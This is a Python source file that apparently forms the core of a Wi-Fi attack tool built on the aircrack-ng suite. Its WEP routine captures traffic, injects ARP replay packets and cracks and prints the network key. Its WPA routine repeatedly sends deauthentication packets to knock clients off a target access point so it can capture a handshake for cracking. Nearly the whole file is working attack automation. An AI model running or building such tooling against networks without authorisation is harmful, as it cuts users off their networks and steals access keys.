import datetime
import re
import subprocess
import time
from pathlib import Path
from typing import Literal

from airhawk.schemas import NotifyFunc


class Sniffing_protocols:
    capture: subprocess.Popen[bytes] | None = None
    arp_replay: subprocess.Popen[bytes] | None = None
    arp_deauth: subprocess.Popen[bytes] | None = None
    check_handshake: subprocess.Popen[bytes] | None = None
    aircrack: subprocess.Popen[str] | None = None

    def __init__(self, prefix: Path, notify: NotifyFunc, log_line=None):
        self.log_line = log_line or (lambda text: None)

        (prefix / "packets").mkdir(parents=True, exist_ok=True)
        self.prefix = prefix
        self.packets_prefix = prefix / "packets"
        self.capture_WEP_packets_prefix = str(
            self.packets_prefix / ("WEP_" + self._get_current_time())
        )
        self.capture_WPA_packets_prefix = str(
            self.packets_prefix / ("WPA_" + self._get_current_time())
        )
        self.notify = notify

    def _get_current_time(self) -> str:
        return "_".join(str(datetime.datetime.now()).split())[:-7]

    def _find_captured_file(self, since: float):
        for _, _, files in self.packets_prefix.walk():
            if len(files) == 0:
                return
            latest_file = self.packets_prefix / files.pop()
            if latest_file.stat().st_mtime < since:
                return None
            return latest_file

    def find_captured_file(self, suffix: Literal[".cap", ".hc22000"] = ".cap"):
        pattern = Path(self.capture_WPA_packets_prefix).name + f"*{suffix}"
        caps = sorted(
            self.packets_prefix.glob(pattern),
            key=lambda f: f.stat().st_mtime,
            reverse=True,
        )
        return caps[0] if caps else None

    def _capture(
        self, bssid: str, channel: str, capture_packets_prefix: str, iface: str
    ):
        if self.capture and self.capture.poll() is None:
            self.capture.terminate()
        self.capture = subprocess.Popen(
            [
                "airodump-ng",
                "--bssid",
                bssid,
                "--channel",
                channel,
                "--write",
                capture_packets_prefix,
                iface,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            stdin=subprocess.DEVNULL,
        )

    def _check_handshake(self, cap: Path) -> bool:
        if cap.suffix != ".cap":
            self.notify("Cannot find capture file", severity="error")
            return False
        try:
            result = subprocess.run(
                ["aircrack-ng", str(cap)],
                capture_output=True,
                text=True,
                timeout=15,
            )
        except subprocess.TimeoutExpired:
            return False
        return bool(re.search(r"[1-9]\d* handshake", result.stdout))

    def WEP(self, iface: str, bssid: str, channel: str) -> str:
        since = time.time() - 1
        deadline = time.time() + 15
        crack_timeout = 30
        try:
            self._capture(bssid, channel, self.capture_WEP_packets_prefix, iface)
            self.arp_replay = subprocess.Popen(
                ["aireplay-ng", "--arpreplay", "-b", bssid, iface],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
            )
            assert self.arp_replay.stdout
            arp_started = False
            for raw_line in self.arp_replay.stdout:
                text = raw_line.decode(errors="ignore").strip()
                self.log_line(text)
                if "got" in text.lower() and "arp" in text.lower():
                    arp_started = True
                    break
                if time.time() > deadline:
                    break
            if not arp_started:
                self.notify(message="No ARP packets captured", severity="error")
                self.arp_replay.terminate()
                return "No ARP packets captured"

            file: Path | None = None
            while time.time() < deadline:
                file = self._find_captured_file(since)
                if file:
                    break
                time.sleep(2)
            if not file:
                self.notify(message="Cannot find capture file", severity="error")
                return "Cannot find capture file"

            self.aircrack = subprocess.Popen(
                ["aircrack-ng", str(file)], stdout=subprocess.PIPE, text=True
            )
            try:
                stdout, _ = self.aircrack.communicate(timeout=crack_timeout)
            except subprocess.TimeoutExpired:
                self.aircrack.terminate()
                self.notify(message="Aircrack timed out", severity="error")
                return "Aircrack timed out"

            if "KEY FOUND!" in stdout:
                key = stdout.split("KEY FOUND! [")[1].split("]")[0].strip()
                self.notify(message=f"Key found: {key}", severity="information")
                return f"Key found: {key}"
            else:
                self.notify(message="Key not found", severity="warning")
                return "Key not found"
        finally:
            self.stop()

    def WPA(self, iface: str, bssid: str, channel: str) -> str:
        deadline = time.time() + 60
        file: Path | None = None
        try:
            self._capture(bssid, channel, self.capture_WPA_packets_prefix, iface)
            while time.time() < deadline:
                self.arp_deauth = subprocess.Popen(
                    ["aireplay-ng", "-D", "--deauth", "16", "-a", bssid, iface],
                    stdout=subprocess.PIPE,
                )
                assert self.arp_deauth.stdout
                for line in self.arp_deauth.stdout:
                    self.log_line(line.decode(errors="ignore").strip())
                if not file:
                    file = self.find_captured_file()
                if file and self._check_handshake(file):
                    self.notify("Handshake is captured!")
                    return "Handshake is captured!"
                time.sleep(4)
            self.notify("Handshake not captured in time", severity="error")
            return "Handshake not captured in time"
        finally:
            self.stop()

    def WPA3(self):
        self.notify("WPA3 is not implemented yet", severity="error")

    def stop(self):
        for proc in [
            self.capture,
            self.arp_replay,
            self.arp_deauth,
            self.check_handshake,
            self.aircrack,
        ]:
            if proc and proc.poll() is None:
                proc.terminate()
